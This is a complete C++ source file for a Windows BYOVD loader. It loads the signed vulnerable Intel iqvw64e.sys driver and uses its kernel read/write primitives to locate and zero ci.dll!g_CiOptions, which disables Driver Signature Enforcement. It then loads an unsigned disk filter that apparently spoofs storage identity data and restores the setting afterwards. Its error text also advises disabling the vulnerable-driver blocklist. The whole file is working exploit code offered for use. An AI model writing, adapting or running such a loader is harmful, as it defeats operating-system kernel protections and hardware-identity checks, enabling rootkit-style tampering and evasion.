// OemCfgLoader.cpp - free BYOVD loader for the kaspoof disk filter.
//
// Loads the signed vulnerable Intel Ethernet diagnostics driver (iqvw64e.sys)
// as a temporary service, uses its arbitrary kernel read/write/map primitives
// to temporarily clear ci.dll!g_CiOptions, starts the unsigned OemCfgFilter
// kernel service, then restores g_CiOptions and unloads the vulnerable driver.
//
// The disk filter (lab/driver/OemCfgFilter.c) attaches to the existing
// \Device\HarddiskN\DRN stacks at runtime and intercepts storage identity
// IOCTLs. It does not need UpperFilters or a boot-start service, and is
// reloaded after each reboot (two-phase design).
//
// Commands:
//   probe  <vuln.sys>                 print ci.dll CiPolicy candidate values
//   load   <vuln.sys> <driver.sys> [seed]
//   status                            exit 0 if the filter control device answers
//   unload                            stop filter (keeps service registration)
//   remove                            stop filter and remove service key
//
// Exit codes: 0 ok, 1 failure, 2 usage.

#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif

#include <windows.h>
#include <winternl.h>
#include <winsvc.h>
#include <cstdio>
#include <cstdint>
#include <cstring>
#include <string>
#include <vector>

#ifndef STATUS_IMAGE_CERT_REVOKED
#define STATUS_IMAGE_CERT_REVOKED ((NTSTATUS)0xC0000428L)
#endif
#ifndef STATUS_OBJECT_NAME_COLLISION
#define STATUS_OBJECT_NAME_COLLISION ((NTSTATUS)0xC0000035L)
#endif

typedef NTSTATUS(NTAPI* NtLoadDriverFn)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI* NtUnloadDriverFn)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI* NtQuerySystemInformationFn)(ULONG, PVOID, ULONG, PULONG);
typedef LONG(WINAPI* RtlGetVersionFn)(PRTL_OSVERSIONINFOW);
typedef NTSTATUS(NTAPI* RtlAdjustPrivilegeFn)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);

static const wchar_t* kVulnService = L"OemCfgByovd";
static const wchar_t* kFilterService = L"OemCfgFilter";
static const wchar_t* kFilterCtlPath = L"\\\\.\\OemCfgFilterCtl";
static const wchar_t* kSeedRegPath = L"SYSTEM\\CurrentControlSet\\Services\\OemCfgFilter\\Parameters";
static const wchar_t* kFilterRegPath = L"SYSTEM\\CurrentControlSet\\Services\\OemCfgFilter";
static const wchar_t* kVulnRegPath = L"SYSTEM\\CurrentControlSet\\Services\\OemCfgByovd";

#define IOCTL_IQVW64E 0x80862007u
#define OEMCFG_IOCTL_STATS 0x00222000u
static const wchar_t* kDefaultFilterPath = L"C:\\ProgramData\\OemCfg\\driver\\OemCfgFilter.sys";

typedef struct _OEMCFG_STATS {
    uint32_t magic;
    uint32_t total_dev_control;
    uint32_t storage_query;
    uint32_t prop_device;
    uint32_t prop_unique_id;
    uint32_t prop_device_id;
    uint32_t prop_protocol;
    uint32_t patch_requests;
    uint32_t patch_completed;
    uint32_t code_count;
    uint32_t last_codes[8];
    uint32_t attached_count;
    uint32_t detached;
} OEMCFG_STATS;

typedef struct _COPY_MEMORY_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t source;
    uint64_t destination;
    uint64_t length;
} COPY_MEMORY_BUFFER_INFO;

typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t return_physical_address;
    uint64_t address_to_translate;
} GET_PHYS_ADDRESS_BUFFER_INFO;

typedef struct _MAP_IO_SPACE_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved;
    uint64_t return_value;
    uint64_t return_virtual_address;
    uint64_t physical_address_to_map;
    uint32_t size;
} MAP_IO_SPACE_BUFFER_INFO;

typedef struct _UNMAP_IO_SPACE_BUFFER_INFO {
    uint64_t case_number;
    uint64_t reserved1;
    uint64_t reserved2;
    uint64_t virt_address;
    uint64_t reserved3;
    uint32_t number_of_bytes;
} UNMAP_IO_SPACE_BUFFER_INFO;

typedef struct _RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION, *PRTL_PROCESS_MODULE_INFORMATION;

typedef struct _RTL_PROCESS_MODULES {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1];
} RTL_PROCESS_MODULES, *PRTL_PROCESS_MODULES;

static HANDLE g_vulnDevice = INVALID_HANDLE_VALUE;
static NtLoadDriverFn g_NtLoadDriver = nullptr;
static NtUnloadDriverFn g_NtUnloadDriver = nullptr;
static NtQuerySystemInformationFn g_NtQuerySystemInformation = nullptr;
static RtlGetVersionFn g_RtlGetVersion = nullptr;
static RtlAdjustPrivilegeFn g_RtlAdjustPrivilege = nullptr;

static void LogLine(const std::wstring& line) {
    HANDLE h = CreateFileW(L"C:\\ProgramData\\OemCfg\\loader.log", FILE_APPEND_DATA,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h != INVALID_HANDLE_VALUE && h != nullptr) {
        std::wstring out = line + L"\r\n";
        DWORD written = 0;
        WriteFile(h, out.data(), (DWORD)(out.size() * sizeof(wchar_t)), &written, nullptr);
        CloseHandle(h);
    }
}

static bool EnablePrivilege(const wchar_t* name) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) return false;
    LUID luid{};
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, name, &luid)) {
        TOKEN_PRIVILEGES tp{};
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr) && GetLastError() == ERROR_SUCCESS;
    }
    CloseHandle(token);
    return ok;
}

static void InitNtdll() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) ntdll = LoadLibraryW(L"ntdll.dll");
    g_NtLoadDriver = (NtLoadDriverFn)GetProcAddress(ntdll, "NtLoadDriver");
    g_NtUnloadDriver = (NtUnloadDriverFn)GetProcAddress(ntdll, "NtUnloadDriver");
    g_NtQuerySystemInformation = (NtQuerySystemInformationFn)GetProcAddress(ntdll, "NtQuerySystemInformation");
    g_RtlGetVersion = (RtlGetVersionFn)GetProcAddress(ntdll, "RtlGetVersion");
    g_RtlAdjustPrivilege = (RtlAdjustPrivilegeFn)GetProcAddress(ntdll, "RtlAdjustPrivilege");
}

static bool RegSetDword(HKEY root, const wchar_t* subkey, const wchar_t* name, DWORD value) {
    HKEY key = nullptr;
    if (RegCreateKeyExW(root, subkey, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS) return false;
    LONG rc = RegSetValueExW(key, name, 0, REG_DWORD, (const BYTE*)&value, sizeof(value));
    RegCloseKey(key);
    return rc == ERROR_SUCCESS;
}

static bool RegSetString(HKEY root, const wchar_t* subkey, const wchar_t* name, const std::wstring& value) {
    HKEY key = nullptr;
    if (RegCreateKeyExW(root, subkey, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS) return false;
    LONG rc = RegSetValueExW(key, name, 0, REG_SZ, (const BYTE*)value.c_str(),
                             (DWORD)((value.size() + 1) * sizeof(wchar_t)));
    RegCloseKey(key);
    return rc == ERROR_SUCCESS;
}

static bool DeleteRegTree(HKEY root, const wchar_t* subkey) {
    return RegDeleteTreeW(root, subkey) == ERROR_SUCCESS;
}

static bool RegGetDword(HKEY root, const wchar_t* subkey, const wchar_t* name, DWORD* out) {
    HKEY key = nullptr;
    if (RegOpenKeyExW(root, subkey, 0, KEY_QUERY_VALUE, &key) != ERROR_SUCCESS) return false;
    DWORD type = 0, size = sizeof(DWORD);
    LONG rc = RegQueryValueExW(key, name, nullptr, &type, (LPBYTE)out, &size);
    RegCloseKey(key);
    return rc == ERROR_SUCCESS && type == REG_DWORD && size == sizeof(DWORD);
}

static bool WriteServiceKey(const wchar_t* serviceRegPath, const std::wstring& imagePath) {
    HKEY key = nullptr;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, serviceRegPath, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS)
        return false;
    std::wstring npath = L"\\??\\" + imagePath;
    bool ok = true;
    ok &= RegSetValueExW(key, L"ImagePath", 0, REG_EXPAND_SZ, (const BYTE*)npath.c_str(),
                         (DWORD)((npath.size() + 1) * sizeof(wchar_t))) == ERROR_SUCCESS;
    DWORD type = 1;
    ok &= RegSetValueExW(key, L"Type", 0, REG_DWORD, (const BYTE*)&type, sizeof(type)) == ERROR_SUCCESS;
    DWORD start = 3; // SERVICE_DEMAND_START
    ok &= RegSetValueExW(key, L"Start", 0, REG_DWORD, (const BYTE*)&start, sizeof(start)) == ERROR_SUCCESS;
    RegCloseKey(key);
    return ok;
}

static std::wstring FullPathOf(const std::wstring& path) {
    wchar_t buf[MAX_PATH * 4];
    DWORD n = GetFullPathNameW(path.c_str(), (DWORD)(sizeof(buf) / sizeof(buf[0])), buf, nullptr);
    if (n == 0 || n >= (DWORD)(sizeof(buf) / sizeof(buf[0]))) return path;
    return std::wstring(buf, n);
}

static std::wstring FileNameOf(const std::wstring& path) {
    size_t pos = path.find_last_of(L"\\/");
    return pos == std::wstring::npos ? path : path.substr(pos + 1);
}

// ---------------------------------------------------------------------------
// Intel vulnerable driver transport (iqvw64e.sys -> \\.\Nal)
// ---------------------------------------------------------------------------

static bool OpenVulnDevice() {
    g_vulnDevice = CreateFileW(L"\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    return g_vulnDevice != INVALID_HANDLE_VALUE && g_vulnDevice != nullptr;
}

static bool LoadVulnDriver(const std::wstring& vulnPath, std::wstring* err) {
    LogLine(L"load_vuln: begin");
    if (OpenVulnDevice()) { LogLine(L"load_vuln: already_open"); return true; }

    if (!EnablePrivilege(SE_DEBUG_NAME) || !EnablePrivilege(SE_LOAD_DRIVER_NAME)) {
        *err = L"failed to enable SeDebugPrivilege/SeLoadDriverPrivilege";
        return false;
    }
    std::wstring full = FullPathOf(vulnPath);
    if (GetFileAttributesW(full.c_str()) == INVALID_FILE_ATTRIBUTES) {
        *err = L"vulnerable driver file missing: " + full;
        return false;
    }
    if (!WriteServiceKey(kVulnRegPath, full)) {
        *err = L"failed to create vulnerable driver service key";
        return false;
    }
    wchar_t regPath[256];
    swprintf(regPath, 256, L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%ls", kVulnService);
    UNICODE_STRING us{};
    RtlInitUnicodeString(&us, regPath);
    NTSTATUS st = g_NtLoadDriver(&us);
    if (!NT_SUCCESS(st)) {
        DeleteRegTree(HKEY_LOCAL_MACHINE, kVulnRegPath);
        wchar_t msg[160];
        swprintf(msg, 160, L"NtLoadDriver(vuln) failed status=0x%08X", (unsigned)st);
        *err = msg;
        if (st == STATUS_IMAGE_CERT_REVOKED)
            *err += L" (blocked by CI vulnerable driver blocklist; disable VulnerableDriverBlocklistEnable / allow the driver)";
        return false;
    }
    if (!OpenVulnDevice()) {
        *err = L"vulnerable driver loaded but \\\\.\\Nal did not open";
        g_NtUnloadDriver(&us);
        DeleteRegTree(HKEY_LOCAL_MACHINE, kVulnRegPath);
        return false;
    }
    return true;
}

static void UnloadVulnDriver() {
    if (g_vulnDevice != INVALID_HANDLE_VALUE && g_vulnDevice != nullptr) {
        CloseHandle(g_vulnDevice);
        g_vulnDevice = INVALID_HANDLE_VALUE;
    }
    if (g_NtUnloadDriver) {
        wchar_t regPath[256];
        swprintf(regPath, 256, L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%ls", kVulnService);
        UNICODE_STRING us{};
        RtlInitUnicodeString(&us, regPath);
        g_NtUnloadDriver(&us);
    }
    DeleteRegTree(HKEY_LOCAL_MACHINE, kVulnRegPath);
}

static bool VulnIoctl(void* buf, DWORD size) {
    DWORD ret = 0;
    return DeviceIoControl(g_vulnDevice, IOCTL_IQVW64E, buf, size, nullptr, 0, &ret, nullptr) != FALSE;
}

static bool ReadKernel(uint64_t address, void* buffer, uint64_t length) {
    if (!address || !buffer || !length) return false;
    COPY_MEMORY_BUFFER_INFO info{};
    info.case_number = 0x33;
    info.source = address;
    info.destination = (uint64_t)(uintptr_t)buffer;
    info.length = length;
    return VulnIoctl(&info, sizeof(info));
}

static bool WriteKernel(uint64_t address, const void* buffer, uint64_t length) {
    if (!address || !buffer || !length) return false;
    COPY_MEMORY_BUFFER_INFO info{};
    info.case_number = 0x33;
    info.source = (uint64_t)(uintptr_t)buffer;
    info.destination = address;
    info.length = length;
    return VulnIoctl(&info, sizeof(info));
}

static bool GetPhysicalAddress(uint64_t address, uint64_t* outPhys) {
    if (!address || !outPhys) return false;
    GET_PHYS_ADDRESS_BUFFER_INFO info{};
    info.case_number = 0x25;
    info.address_to_translate = address;
    if (!VulnIoctl(&info, sizeof(info))) return false;
    *outPhys = info.return_physical_address;
    return info.return_physical_address != 0;
}

static uint64_t MapIoSpace(uint64_t phys, uint32_t size) {
    MAP_IO_SPACE_BUFFER_INFO info{};
    info.case_number = 0x19;
    info.physical_address_to_map = phys;
    info.size = size;
    if (!VulnIoctl(&info, sizeof(info))) return 0;
    return info.return_virtual_address;
}

static bool UnmapIoSpace(uint64_t virt, uint32_t size) {
    UNMAP_IO_SPACE_BUFFER_INFO info{};
    info.case_number = 0x1A;
    info.virt_address = virt;
    info.number_of_bytes = size;
    return VulnIoctl(&info, sizeof(info));
}

static bool WriteKernelRo(uint64_t address, const void* buffer, uint32_t size) {
    uint64_t phys = 0;
    if (!GetPhysicalAddress(address, &phys)) return false;
    uint64_t mapped = MapIoSpace(phys, size);
    if (!mapped) return false;
    bool ok = WriteKernel(mapped, buffer, size);
    UnmapIoSpace(mapped, size);
    return ok;
}

static uint64_t GetModuleBase(const wchar_t* leafName) {
    ULONG len = 0;
    g_NtQuerySystemInformation(11 /*SystemModuleInformation*/, nullptr, 0, &len);
    if (!len) return 0;
    std::vector<BYTE> buf(len + 0x1000);
    ULONG ret = 0;
    NTSTATUS st = g_NtQuerySystemInformation(11, buf.data(), (ULONG)buf.size(), &ret);
    if (!NT_SUCCESS(st)) return 0;
    auto* modules = (RTL_PROCESS_MODULES*)buf.data();
    for (ULONG i = 0; i < modules->NumberOfModules; ++i) {
        const char* full = (const char*)modules->Modules[i].FullPathName;
        // ASCII path from kernel; compare leaf case-insensitively.
        std::wstring wpath;
        for (const unsigned char* p = (const unsigned char*)full; *p; ++p) wpath.push_back((wchar_t)*p);
        size_t pos = wpath.find_last_of(L"\\/");
        std::wstring leaf = pos == std::wstring::npos ? wpath : wpath.substr(pos + 1);
        if (_wcsicmp(leaf.c_str(), leafName) == 0) {
            return (uint64_t)(uintptr_t)modules->Modules[i].ImageBase;
        }
    }
    return 0;
}

typedef struct _CI_SECTION_INFO {
    uint64_t base = 0;
    uint32_t rva = 0;
    uint32_t vsize = 0;
    uint32_t rawsize = 0;
    bool found = false;
} CI_SECTION_INFO;

static bool ParseCiPolicySection(uint64_t ciBase, CI_SECTION_INFO* out) {
    BYTE dos[0x40];
    if (!ReadKernel(ciBase, dos, sizeof(dos))) return false;
    auto* dosHdr = (IMAGE_DOS_HEADER*)dos;
    if (dosHdr->e_magic != IMAGE_DOS_SIGNATURE) return false;
    IMAGE_NT_HEADERS64 nt{};
    if (!ReadKernel(ciBase + (uint32_t)dosHdr->e_lfanew, &nt, sizeof(nt))) return false;
    if (nt.Signature != IMAGE_NT_SIGNATURE || nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    WORD nsec = nt.FileHeader.NumberOfSections;
    if (!nsec || nsec > 96) return false;
    std::vector<IMAGE_SECTION_HEADER> secs(nsec);
    uint64_t secAddr = ciBase + (uint32_t)dosHdr->e_lfanew + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) +
                       nt.FileHeader.SizeOfOptionalHeader;
    if (!ReadKernel(secAddr, secs.data(), (uint64_t)nsec * sizeof(IMAGE_SECTION_HEADER))) return false;
    out->base = ciBase;
    for (WORD i = 0; i < nsec; ++i) {
        char name[9]{};
        memcpy(name, secs[i].Name, 8);
        if (strcmp(name, "CiPolicy") == 0) {
            out->rva = secs[i].VirtualAddress;
            out->vsize = secs[i].Misc.VirtualSize;
            out->rawsize = secs[i].SizeOfRawData;
            out->found = true;
            return true;
        }
    }
    return false;
}

typedef struct _CI_OPTIONS_INFO {
    uint64_t address = 0;
    uint32_t offset = 0;
    uint32_t value = 0;
    CI_SECTION_INFO sec;
} CI_OPTIONS_INFO;

static bool FindCiOptions(CI_OPTIONS_INFO* out) {
    uint64_t ciBase = GetModuleBase(L"ci.dll");
    if (!ciBase) return false;
    CI_SECTION_INFO sec;
    if (!ParseCiPolicySection(ciBase, &sec)) return false;

    RTL_OSVERSIONINFOW osvi{};
    osvi.dwOSVersionInfoSize = sizeof(osvi);
    if (g_RtlGetVersion) g_RtlGetVersion(&osvi);
    DWORD build = osvi.dwBuildNumber;

    // g_CiOptions lives in the CiPolicy section: +0x8 on build >= 26100
    // (26H1/24H2 servicing) and +0x4 on older builds. Try preferred first,
    // then the other if the preferred value is not a plausible DSE mask.
    uint32_t candidates[2] = { build >= 26100 ? 8u : 4u, build >= 26100 ? 4u : 8u };
    for (uint32_t off : candidates) {
        if (off + 4 > sec.vsize && sec.vsize != 0) continue;
        uint32_t v = 0;
        if (!ReadKernel(ciBase + sec.rva + off, &v, sizeof(v))) continue;
        if ((v & 0x6u) == 0x6u && v < 0x01000000u) {
            out->address = ciBase + sec.rva + off;
            out->offset = off;
            out->value = v;
            out->sec = sec;
            return true;
        }
    }
    return false;
}

// ---------------------------------------------------------------------------
// Filter driver lifecycle
// ---------------------------------------------------------------------------

static bool FilterCtlAnswers() {
    HANDLE h = CreateFileW(kFilterCtlPath, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE || !h) return false;
    CloseHandle(h);
    return true;
}

static bool GetFilterStats(OEMCFG_STATS* out) {
    HANDLE h = CreateFileW(kFilterCtlPath, GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE || !h) return false;
    OEMCFG_STATS st{};
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(h, OEMCFG_IOCTL_STATS, nullptr, 0, &st, sizeof(st), &ret, nullptr);
    CloseHandle(h);
    if (!ok) return false;
    if (out) *out = st;
    return true;
}

static bool LoadFilter(const std::wstring& driverPath, const std::wstring& seed, std::wstring* err) {
    if (!EnablePrivilege(SE_DEBUG_NAME) || !EnablePrivilege(SE_LOAD_DRIVER_NAME)) {
        *err = L"failed to enable driver load privileges";
        return false;
    }
    std::wstring full = FullPathOf(driverPath);
    if (GetFileAttributesW(full.c_str()) == INVALID_FILE_ATTRIBUTES) {
        *err = L"filter driver file missing: " + full;
        return false;
    }
    // A previously loaded module cannot be replaced in the same boot (even if
    // detached, the loaded image keeps the file locked). Require a reboot.
    if (FilterCtlAnswers()) {
        *err = L"OemCfgFilter module is already loaded in this boot (reboot required to reload)";
        LogLine(L"load_filter: module_already_loaded_reboot_required");
        return false;
    }
    LogLine(L"load_filter: begin");
    if (!WriteServiceKey(kFilterRegPath, full)) {
        *err = L"failed to write OemCfgFilter service key";
        return false;
    }
    if (!RegSetString(HKEY_LOCAL_MACHINE, kSeedRegPath, L"Seed", seed)) {
        *err = L"failed to write filter seed";
        return false;
    }

    // Locate and clear g_CiOptions, load the unsigned filter, restore.
    CI_OPTIONS_INFO ci;
    if (!FindCiOptions(&ci)) {
        *err = L"could not locate ci.dll!g_CiOptions";
        LogLine(L"load_filter: ci_options_not_found");
        return false;
    }
    {
        wchar_t buf[128];
        swprintf(buf, 128, L"load_filter: ci_options value=0x%X offset=0x%X", ci.value, ci.offset);
        LogLine(buf);
    }
    uint32_t zero = 0;
    if (!WriteKernelRo(ci.address, &zero, sizeof(zero))) {
        *err = L"failed to write g_CiOptions (KDP/VBS may be protecting ci.dll)";
        return false;
    }
    uint32_t verify = 0xFFFFFFFF;
    ReadKernel(ci.address, &verify, sizeof(verify));
    if (verify != 0) {
        WriteKernelRo(ci.address, &ci.value, sizeof(ci.value));
        *err = L"g_CiOptions write did not stick (KDP/VBS protection)";
        return false;
    }
    wprintf(L"ci_options=0x%X offset=0x%X dse_patched=True\n", ci.value, ci.offset);
    LogLine(L"load_filter: dse_patched");

    wchar_t regPath[256];
    swprintf(regPath, 256, L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%ls", kFilterService);
    UNICODE_STRING us{};
    RtlInitUnicodeString(&us, regPath);
    NTSTATUS st = g_NtLoadDriver(&us);
    if (!NT_SUCCESS(st)) {
        WriteKernelRo(ci.address, &ci.value, sizeof(ci.value));
        wchar_t msg[128];
        swprintf(msg, 128, L"NtLoadDriver(OemCfgFilter) failed status=0x%08X", (unsigned)st);
        *err = msg;
        LogLine(msg);
        return false;
    }
    LogLine(L"load_filter: NtLoadDriver_ok");

    // Restore DSE immediately; the driver is already resident.
    bool restored = WriteKernelRo(ci.address, &ci.value, sizeof(ci.value));
    uint32_t after = 0;
    ReadKernel(ci.address, &after, sizeof(after));
    if (!restored || after != ci.value) {
        *err = L"failed to restore g_CiOptions";
        return false;
    }
    wprintf(L"dse_restored=True ci_options_after=0x%X\n", after);
    LogLine(L"load_filter: dse_restored");
    if (!FilterCtlAnswers()) {
        *err = L"filter loaded but control device did not answer";
        LogLine(L"load_filter: ctl_no_answer");
        return false;
    }
    LogLine(L"load_filter: ctl_ok");
    return true;
}

static bool UnloadFilter(bool removeService) {
    // Never detach/delete live storage-stack filter devices: volume/partmgr and
    // cached handles may still reference them, which corrupts filesystem I/O
    // and can kill critical processes (csrss 0xEF). The filter stays attached
    // until reboot; this command only marks/cleans the service registration.
    LogLine(L"unload_filter: reboot_required (filter stays attached until restart)");
    if (removeService) DeleteRegTree(HKEY_LOCAL_MACHINE, kFilterRegPath);
    return true;
}

static void PrintUsage() {
    wprintf(L"usage: OemCfgLoader.exe probe <vuln.sys>\n");
    wprintf(L"       OemCfgLoader.exe load <vuln.sys> <filter.sys> [seed]\n");
    wprintf(L"       OemCfgLoader.exe status | unload | remove\n");
}

int wmain(int argc, wchar_t** argv) {
    InitNtdll();
    if (argc < 2) { PrintUsage(); return 2; }
    std::wstring cmd = argv[1];

    if (cmd == L"status") {
        OEMCFG_STATS st{};
        bool have = GetFilterStats(&st);
        bool attached = have && st.attached_count > 0;
        wprintf(L"driver_loaded=%ls module_loaded=%ls attached=%u\n",
                attached ? L"True" : L"False", have ? L"True" : L"False",
                have ? st.attached_count : 0u);
        return attached ? 0 : 1;
    }
    if (cmd == L"stats") {
        OEMCFG_STATS st{};
        if (!GetFilterStats(&st)) {
            wprintf(L"driver_loaded=False\n");
            return 1;
        }
        wprintf(L"driver_loaded=%ls total=%u storage_query=%u device_prop=%u unique_id=%u device_id=%u protocol=%u patch_requests=%u patch_completed=%u code_count=%u codes=",
                st.attached_count ? L"True" : L"False",
                st.total_dev_control, st.storage_query, st.prop_device, st.prop_unique_id,
                st.prop_device_id, st.prop_protocol, st.patch_requests, st.patch_completed, st.code_count);
        for (int i = 0; i < 8; ++i) wprintf(L"%s0x%X", i ? L"," : L"", st.last_codes[i]);
        wprintf(L" attached=%u detached=%u\n", st.attached_count, st.detached);
        return st.attached_count > 0 ? 0 : 1;
    }
    if (cmd == L"unload" || cmd == L"remove") {
        bool ok = UnloadFilter(cmd == L"remove");
        OEMCFG_STATS st{};
        bool have = GetFilterStats(&st);
        bool attached = have && st.attached_count > 0;
        wprintf(L"driver_loaded=%ls module_loaded=%ls\n", attached ? L"True" : L"False", have ? L"True" : L"False");
        wprintf(L"unload_ok=%ls restart_required_to_unload_module=%ls\n", ok ? L"True" : L"False", have ? L"True" : L"False");
        return ok ? 0 : 1;
    }
    if (argc < 3) { PrintUsage(); return 2; }

    std::wstring err;
    if (!LoadVulnDriver(argv[2], &err)) {
        wprintf(L"error: %ls\n", err.c_str());
        return 1;
    }
    if (cmd == L"probe") {
        CI_OPTIONS_INFO ci;
        bool found = FindCiOptions(&ci);
        uint64_t ciBase = GetModuleBase(L"ci.dll");
        RTL_OSVERSIONINFOW osvi{};
        osvi.dwOSVersionInfoSize = sizeof(osvi);
        if (g_RtlGetVersion) g_RtlGetVersion(&osvi);
        wprintf(L"build=%lu ci_base_found=%ls\n", osvi.dwBuildNumber, ciBase ? L"True" : L"False");
        if (found) {
            wprintf(L"cipolicy_rva=0x%X vsize=0x%X ci_options_offset=0x%X value=0x%X\n",
                    ci.sec.rva, ci.sec.vsize, ci.offset, ci.value);
        } else {
            CI_SECTION_INFO sec;
            if (ciBase && ParseCiPolicySection(ciBase, &sec)) {
                wprintf(L"cipolicy_rva=0x%X vsize=0x%X raw=0x%X\n", sec.rva, sec.vsize, sec.rawsize);
                for (uint32_t off : {0u, 4u, 8u, 12u, 16u}) {
                    uint32_t v = 0;
                    if (ReadKernel(ciBase + sec.rva + off, &v, 4)) wprintf(L"  +0x%X=0x%X\n", off, v);
                }
            } else {
                wprintf(L"cipolicy_section=False\n");
            }
        }
        UnloadVulnDriver();
        return found ? 0 : 1;
    }
    if (cmd == L"load") {
        if (argc < 4) { UnloadVulnDriver(); PrintUsage(); return 2; }
        std::wstring seed = argc >= 5 ? argv[4] : L"oemcfg-default";
        bool ok = LoadFilter(argv[3], seed, &err);
        UnloadVulnDriver();
        if (!ok) {
            wprintf(L"error: %ls\n", err.c_str());
            return 1;
        }
        wprintf(L"driver_loaded=True\n");
        return 0;
    }
    UnloadVulnDriver();
    PrintUsage();
    return 2;
}
